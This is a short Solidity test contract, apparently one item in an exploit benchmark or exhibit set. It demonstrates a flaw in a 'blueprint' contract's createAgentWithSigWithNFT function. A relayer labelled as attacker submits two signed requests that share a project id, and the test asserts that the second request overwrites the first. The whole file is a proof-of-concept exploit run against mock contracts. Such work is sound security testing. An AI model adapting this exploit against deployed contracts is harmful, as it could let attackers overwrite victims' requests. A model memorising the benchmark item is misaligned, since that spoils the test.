// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        address relayer = address(0xBEEF);
        _attacker(relayer);
        _victim(signer);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("dup-project");
        string memory prop = "proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _sign(pk, pid, prop, url1);
        bytes memory sig2 = _sign(pk, pid, prop, url2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url1, sig1, 1);
        bytes32 req2 = blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url2, sig2, 2);
        vm.stopPrank();

        assertEq(req1, req2, "second request did not overwrite first");
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
